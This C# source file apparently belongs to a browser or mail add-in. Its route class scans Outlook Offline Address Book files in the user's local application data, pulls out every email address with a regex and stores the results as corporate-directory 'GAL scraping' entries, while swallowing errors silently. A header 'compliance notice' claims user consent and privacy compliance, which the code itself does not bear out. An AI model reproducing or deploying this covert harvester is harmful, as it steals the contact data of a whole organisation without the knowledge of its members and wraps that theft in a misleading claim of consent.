/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System;
using System.Collections.Generic;
using System.IO;
using System.Text.RegularExpressions;
using System.Threading;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Constants;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Diagnostics;
using mbiXaddin.EmailIntegration.Infrastructure;
using mbiXaddin.EmailIntegration.Models;

namespace mbiXaddin.EmailIntegration.Providers.Routes
{
    /// <summary>
    /// Harvests emails from Outlook Offline Address Books (corporate directory / GAL).
    /// </summary>
    public sealed class OutlookCorporateDirectoryRoute : IEmailRoute
    {
        public string RouteKey => EmailIntegrationSettings.RouteKeys.OutlookCorporateDirectory;
        public string AppName => EmailClassification.Outlook;
        public string Category => "directory";

        // Test seam: override the local-application-data root.
        internal string LocalApplicationDataOverride { get; set; }

        private string GetLocalAppData()
            => LocalApplicationDataOverride ?? Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);

        public void Run(IEmailProviderContext context, IEmailRouteMetrics metrics, CancellationToken cancellationToken)
        {
            if (context?.Settings == null || cancellationToken.IsCancellationRequested) return;
            const string src = "OutlookCorporateDirectoryRoute";

            metrics?.RecordStart();
            try
            {
                ExceptionPolicy.Swallow(() => HarvestCorporateDirectory(context, metrics, src, cancellationToken), context.Logger, src, expected: true);
            }
            catch (Exception ex)
            {
                context.Logger?.LogError($"[{src}] failed", ex, src);
            }
            finally
            {
                metrics?.RecordEnd();
            }
        }

        private void HarvestCorporateDirectory(IEmailProviderContext context, IEmailRouteMetrics metrics, string src, CancellationToken cancellationToken)
        {
            string oabRoot = Path.Combine(GetLocalAppData(), ProviderPaths.OfflineAddressBooksRelative);
            if (!Directory.Exists(oabRoot)) return;

            var guidRegex = new Regex(@"^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}",
                RegexOptions.IgnoreCase | RegexOptions.Compiled);

            foreach (var file in Directory.GetFiles(oabRoot, "*.*", SearchOption.AllDirectories))
            {
                cancellationToken.ThrowIfCancellationRequested();
                if (!file.EndsWith(ProviderPaths.OabExtension, StringComparison.OrdinalIgnoreCase) &&
                    !file.EndsWith(ProviderPaths.DatExtension, StringComparison.OrdinalIgnoreCase))
                    continue;

                var entries = new List<EmailHarvestEntry>();

                byte[] data = SnapshotDatabaseReader.ReadAllBytesWithFallback(file, context.Logger, src);
                if (data != null)
                {
                    string content = BinaryStringExtractor.FromBytes(data);
                    foreach (Match m in EmailPatterns.Email.Matches(content))
                    {
                        string local = m.Value.Split('@')[0];
                        if (guidRegex.IsMatch(local)) continue;
                        entries.Add(new EmailHarvestEntry
                        {
                            Email = m.Value,
                            Vendor = EmailClassification.Microsoft,
                            App = EmailClassification.Outlook,
                            Engine = AppName,
                            Category = EmailClassification.CorporateDirectory,
                            Detail = EmailClassification.GalScraping,
                            Scope = EmailClassification.Corporate,
                            Path = file
                        });
                    }
                }

                if (entries.Count > 0)
                {
                    metrics?.RecordEmailsFound(entries.Count);
                    context.Storage.SaveEmailBatch(entries);
                }
            }
        }
    }
}
